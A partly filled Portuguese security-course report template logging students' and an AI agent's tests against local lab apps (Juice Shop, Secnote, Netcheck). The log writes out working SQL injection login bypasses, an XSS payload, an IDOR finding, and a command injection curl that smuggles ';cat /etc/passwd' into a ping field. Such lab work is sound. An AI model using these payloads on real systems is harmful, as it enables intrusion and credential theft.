# Relatório de Execução, Evidências e Achados

*Segurança em Computação - 2026/2*

*Template de uso opcional quanto às seções e ao formato dos achados. Altere todos os textos entre colchetes e em itálico. Limite total: 15 páginas quando convertido para PDF.*

---

**Grupo:** 2026130716

**Integrantes:** Matheus Saick De Martin, Pedro Igor Gomes de Morais

**Identificador do grupo (GROUP_ID):** 2026130716

---

## 1. Identificação e escopo


### 1.1 Sistemas e Versões Testados

### 1.2 Ambiente

### 1.3 Ferramentas 

### 1.4 Agente de I.A

### 1.5 Divisão de Trabalho

*1 página.*

- **Sistemas e versões testados:** [lista, com versões e imagens usadas].
- **Ambiente:** [sistema operacional, Docker, máquina virtual ou usuário dedicado, rede isolada].
- **Ferramentas:** [nmap, curl, proxy HTTP, outras].
- **Agente de IA:** [usou ou não; framework, modelo, local ou hospedado; se hospedado, declare que deixou de ser 100% local; telemetria desligada: sim/não].
- **Divisão do trabalho:** [quem fez o quê].

## 2. Execução dos testes (log de evidências)

*1 a 2 páginas. Uma linha por tentativa relevante, deu certo ou não — é o registro do que de fato foi feito, não só do que virou achado.*

| Data/hora | Sistema | Ação ou comando testado | Como | Resultado observado | Evidência (anexo) |
|---|---|---|---|---|---|
|18:01 05/12/2026 | Juice Shop | Prompt: Perform initial reconnaissance of http://127.0.0.1:3000. Identify routes not linked in the navigation, missing security headers, and any exposed version information. you can and must have preference to use execute_code with python (requests) instead of generic_linux_command to avoid problems but if you call generic_linux_command, always use session_id: "" to avoid erros with null. you can also use nmap to scan. Write a file saying to me how to reproduce the findings executing commands via terminal like curl or nmap. | Agente: qwen3.5:27b | o Agente foi capaz de Encontrar cabeçalhos faltantes quando deu GET (Strict-Transport-Security, Content-Security-Policy, X-XSS-Protection, Referrer-Policy) e listar rotas como /robots.txt, /config.json, /backup.sql, /admin, /users | juice_shop_test.jsonl |
| 18:24 05/12/2026| Juice Shop | curl -I http://127.0.0.1:3000 | Manual | Cabeçalhos Strict-Transport-Security, Content-Security-Policy, X-XSS-Protection, Referrer-Policy faltantes | cabecalhos faltantes.png |
| 17:19 06/12/2026 | Juice Shop | Fazer Login em uma conta criada e observar o POST que foi feito com os dados | Manual | o endpoint utilizado para fazer login é /rest/user/login | discovering_endpoint.png |
| 17:56 06/12/2026 | Juice Shop | Prompt: There is an application running on http://127.0.0.1:3000, it has a login endpoint on http://127.0.0.1:3000/rest/user/login. The payload has two fields: email and username (example: {email: "matheus@123.com", password: "Matheus123@"}). Try to see if its possible to do a SQL INJECTION on this endpoint. Analyse the resquest response to see if the sql try was sucessful or not. Write a file saying to me how to reproce your findings. | Agente: qwen3.5:27b | Dois possíveis SQL INJECTIONS, email: ' OR '1'='1' --, email: ' OR 1=1--. Ambos retornaram token de conexão na response do servidor.  | correct_juice_shop_sql_injection_agent_finding.png, correct_juice_shop_01_sql_injection.jsonl  |
| 18:05 06/12/2026 | Juice Shop | Entrar na página de login e conseguir entra como admin usando email: ' OR 1=1-- e senha: 123 (SQL INJECTION) | Manual | Sucesso de Login na conta Admin (admin@juice-sh.op) | sql_injection_manual_01.png, sql_injection_manual_02.png |
| 18:45 05/12/2026 | Linux com 5090 | Prompt: There is an application running on http://127.0.0.1:3000, it has a login page http://127.0.0.1:3000/login, try to perform an SQL INJECTION and get admin acess. you can and must have preference to use execute_code with python (requests) instead of generic_linux_command to avoid problems but if you call generic_linux_command, always use session_id: "" to avoid erros with null. you can also use nmap to scan. Write a file saying to me how to reproce your findings executing commands via terminal. | Agente: qwen3.5:27b  | payload {"username" : "' OR '1'='1", "password": "anything"} consegue fazer login | juice_shop_sql_injection.jsonl, sql_injection_agent.png |
| 19:09 05/12/2026 | Linux com 5090 | python3 -c "import requests; r = requests.post(\"http://127.0.0.1:3000/login\", json={'username': \"' or '1'='1\", 'password': 'anything'}); print(r.status_code)" | Manual | status 200 OK de resposta | sql_injection_manual.png |
| 19:35 05/12/2026 | Linux com 5090 | Prompt: There is an application running on http://127.0.0.1:3000, it has a register page http://127.0.0.1:3000/register. Maybe there is no field validation on the server's side, try to create a user with a empty email and empty password. you can and must have preference to use execute_code with python (requests) instead of generic_linux_command to avoid problems but if you call generic_linux_command, always use session_id: "" to avoid erros with null. you can also use nmap to scan. Write a file saying to me how to reproce your findings executing commands via terminal | Agente: qwen3.5:27b | Registro com payload de email e password vazio funcionou | juice_shop_02_empty_registration.jsonl  |
| horas | Linux com 5090 | curl -X POST http://127.0.0.1:3000/register   -H "Content-Type: application/json"   -d '{"email": "", "password": ""}'   -v | Manual | Reposta com status 200 OK e contou no score-board do desafio | empty_register_manual.png |
| 20:10 05/12/2026 | Juice Shop | Ir na página inicial e colocar código xss na barra de pesquisa. http://127.0.0.1:3000/#/search?q=%3Ciframe%20src%3D%22javascript:alert(%60Ola_Mundo%60)%22%3E (Colocar na barra de pesquisa algum comando xss) | Manual | Servidor executou o código enviado e foi observado a caixa com mensagem "Ola_Mundo" na tela  | xss_atack.png |
| 16:18 06/12/2026 | Secnote | curl 127.0.0.1:4000 | Manual | servidor respondeu mostrando que tem 2 enpoints: /api/login, /api/notes | curl_secnote.png |
| 18:47 06/12/2026 | Secnote | Prompt: There is an application running on http://127.0.0.1:4000, it has a login endpoint on http://127.0.0.1:4000/api/login. The payload has two fields: username and password. Try to see if its possible to do a SQL INJECTION on this endpoint. Analyse the resquest response to see if the sql try was sucessful or not. | Agente: qwen3.5:27b | Servidor respondeu confirmando login na conta da "ana" de id=1 com "username" : "' OR '1'='1'--" ({'message': 'login bem-sucedido', 'user': {'id': 1, 'username': 'ana', 'role': 'user'}) e na conta admin com username: "admin'--" ({'message': 'login bem-sucedido', 'user': {'id': 3, 'username': 'admin', 'role': 'admin'}}) | secnote_sql_injection_agent_finding_admin.png, secnote_sql_injection_agent_finding_ana.png, secnote_sql_injection.jsonl |
| 19:28 06/12/2026 | Secnote | executar 2 posts no terminal: python3 -c "import requests; r = requests.post('http://127.0.0.1:4000/api/login', json={'username': \"' OR '1'='1'--\", 'password': '123'}); print(r.status_code) ; print(r.json())", python3 -c "import requests; r = requests.post('http://127.0.0.1:4000/api/login', json={'username': \"admin'--\", 'password': '123'}); print(r.status_code) ; print(r.json())" | Manual | status Ok e dados dos usuários: ('id': 1, 'username': 'ana', 'role': 'user'), ('id': 3, 'username': 'admin', 'role': 'admin') | secnote_sql_injection_manual.png |
| 19:55 06/12/2026 | Secnote | Executar no terminal um GET no endpoint /api/notes passando na variável de header x-user-id vários valores de id diferentes. | Manual | Não precisa enviar token de login, e os id's 1,2 3 retornam as notas dos usuários sem autenticação. Flag resgatada: 'FLAG{secnote_admin_sqli_ok_g2026130716}' | secnote_id_brute_force_code.txt, secnote_no_auth_on_notes.png |
| 20:11 06/12/2026 | Netcheck | Prompt: There is an application running on http://127.0.0.1:4001,it has a endpoint POST /api/ping {"host": "<host ou ip>"} to execute a ping command. Explore possible vunerabilities that can be performed in this endpoint. Write a file saying to me how to reproce your findings. | Agente: qwen3.5:27b | Foi possível realizar OS command injection, porque o servidor executa o valor do host direto no comando, o agente relatou que funciona com vários separadores (pipe, semicolon, &&) e com isso foi possível pegar arquivos sensíveis (/etc/passwd, /etc/shadow) | netcheck_command_injection_agent_finding.png, netcheck_command_injection.jsonl |
| 20:28 06/12/2026 | Netcheck | Execução de curl no terminal: curl -X POST http://127.0.0.1:4001/api/ping -H "Content-Type: application/json" -d '{"host": "8.8.8.8;cat /etc/passwd"}'. Tentiva de acessar arquivo sensível. | Manual | Foi possível retornar o conteúdo do arquivo com sucesso (/etc/passwd/), o comando foi executado no servidor | netcheck_command_injection_manual_passwd_example.png |
| 21:01 06/12/2026 | Netcheck | Prompt: There is an application running on http://127.0.0.1:4001. Try to explore this address and list for me endpoints associated with this application. i know the /api/ping endpoint, try to find others. you can and must have preference to use execute_code with python (requests) instead of generic_linux_command to avoid problems, but if you call generic_linux_command, always use session_id: "" to avoid erros with null. you can also use nmap to scan. Write a file saying to me how to reproce your findings executing commands via terminal | Agente: qwen3.5:27b | Foi encontrado o endpoint /api/status | netcheck_unknown_stauts_endpoint_agent_finding.png, netcheck_status_endpoint.jsonl |
| 21:10 06/12/2026 | Netcheck | Executar no terminal: curl 127.0.0.1:4001/api/status | Manual | Informação de status sobre o servidor, sem a necessidade de autenticação (informação sensível), informação: {"service":"netcheck","internal_group_tag":"netcheck-internal-g2026130716","config_note":"modo de diagnostico habilitado para todos os hosts da rede interna"} (FLAG encontrada) | netcheck_status_endpoint_manual.png |

*"Como": Agente, Ferramenta ou Manual. "Evidência": referência ao arquivo correspondente no .zip de anexos (ex.: `logs/secnote_01.txt`). Achados da seção 4 podem referenciar a linha correspondente deste log.*

## 3. Quadro-resumo de achados

*1 página. Uma linha por achado. "Como": Agente, Ferramenta ou Manual. "Validado": sim somente se você mesmo confirmou com evidência.*

| ID | Sistema | Título | CWE / OWASP | Severidade | Como | Validado |
|---|---|---|---|---|---|---|
| JS-01 | Juice Shop | | | | | |
| JS-02 | Juice Shop | | | | | |
| APP-01 | App | | | | | |
| APP-02 | App | | | | | |

**Escala de severidade:**

| Baixa / Informativa | Média | Alta | Crítica |
|---|---|---|---|
| Impacto limitado ou achado informativo, difícil de explorar | Impacto moderado, ou exploração com pré-condições | Impacto relevante e exploração razoavelmente simples | Impacto grave (ex.: acesso administrativo, vazamento amplo) e exploração simples |

*Classifique cada achado em um desses quatro níveis, com uma justificativa curta (impacto e facilidade de exploração). Calcular o vetor e a nota CVSS 3.1 completos (calculadora do FIRST, first.org/cvss/calculator/3.1) é **opcional** e vale como bônus.*

## 4. Achados detalhados

*Um bloco por achado, no formato abaixo. Entre 5 e 7 páginas no total. O bloco a seguir é um EXEMPLO FICTÍCIO apenas para mostrar o nível de detalhe esperado: apague-o.*

### EXEMPLO-00 — Ausência de cabeçalho de segurança (fictício, apague)

| | |
|---|---|
| **Sistema / componente** | Aplicação web de exemplo, resposta da página inicial. |
| **Classificação** | CWE-1021 (restrição imprópria de quadros de interface) / OWASP A05 (Configuração de segurança incorreta). |
| **Severidade** | Média. Justificativa: impacto limitado à integridade, requer que outro usuário clique em um link malicioso. *(Vetor CVSS opcional, para bônus: `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:N/A:N`, 4,3 — valores ilustrativos.)* |
| **Descrição** | A resposta HTTP não inclui cabeçalho que impeça a exibição da página dentro de quadros de outros sites. |
| **Passos de reprodução** | 1. Enviar uma requisição GET à página inicial. 2. Inspecionar os cabeçalhos da resposta. 3. Observar a ausência do cabeçalho. |
| **Evidência** | [cabeçalhos da resposta ou captura de tela] |
| **Impacto** | Um site malicioso poderia embutir a página e induzir cliques indevidos de um usuário. |
| **Recomendação (opcional)** | Definir a política de quadros no servidor (por exemplo, restringir ao próprio domínio) e validar em ambiente de teste. |
| **Como foi encontrado** | Ferramenta (inspeção de cabeçalhos). Validado manualmente: sim. |

**Seu achado (copie este bloco para cada achado):**

### [ID] — [título curto do achado]

| | |
|---|---|
| **Sistema / componente** | |
| **Classificação** | [CWE e/ou categoria OWASP] |
| **Severidade** | [Crítica / Alta / Média / Baixa]. Justificativa: [impacto e facilidade de exploração em 1-2 frases]. *(Vetor CVSS opcional, para bônus: CVSS:3.1/...)* |
| **Descrição** | [o que é a falha e por que ela existe] |
| **Passos de reprodução** | [numerados, o suficiente para outra pessoa repetir] |
| **Evidência** | [requisição/resposta, saída de comando, captura de tela, com data e hora] |
| **Impacto** | [o que um atacante conseguiria e sob quais condições] |
| **Recomendação (opcional)** | [sugestão breve de mitigação, se quiser — não é obrigatório] |
| **Como foi encontrado** | [Agente / Ferramenta / Manual]. Validado manualmente: [sim/não] |

## 5. Uso do agente e das ferramentas

*1 a 2 páginas. Seja honesto: um relato franco sobre o que falhou vale mais que um relato otimista.*

- **O que funcionou:** [ ]
- **O que falhou:** [erros de execução, travamentos, tempo]
- **Alucinações (afirmou algo que não existe):** [exemplos e como você descobriu]
- **Falsos negativos (deixou de ver algo que existe):** [exemplos]
- **Tempo e custo:** [tempo total, nº de tentativas, modelo, custo se houve]
- **Sem agente?** [por que, e que limites sentiu comparando com o que se poderia automatizar]

## 6. Conclusão

*Um parágrafo curto ou 0,5 página. O que foi encontrado, no geral, e as principais limitações do processo de teste (tempo, ferramentas, agente).*


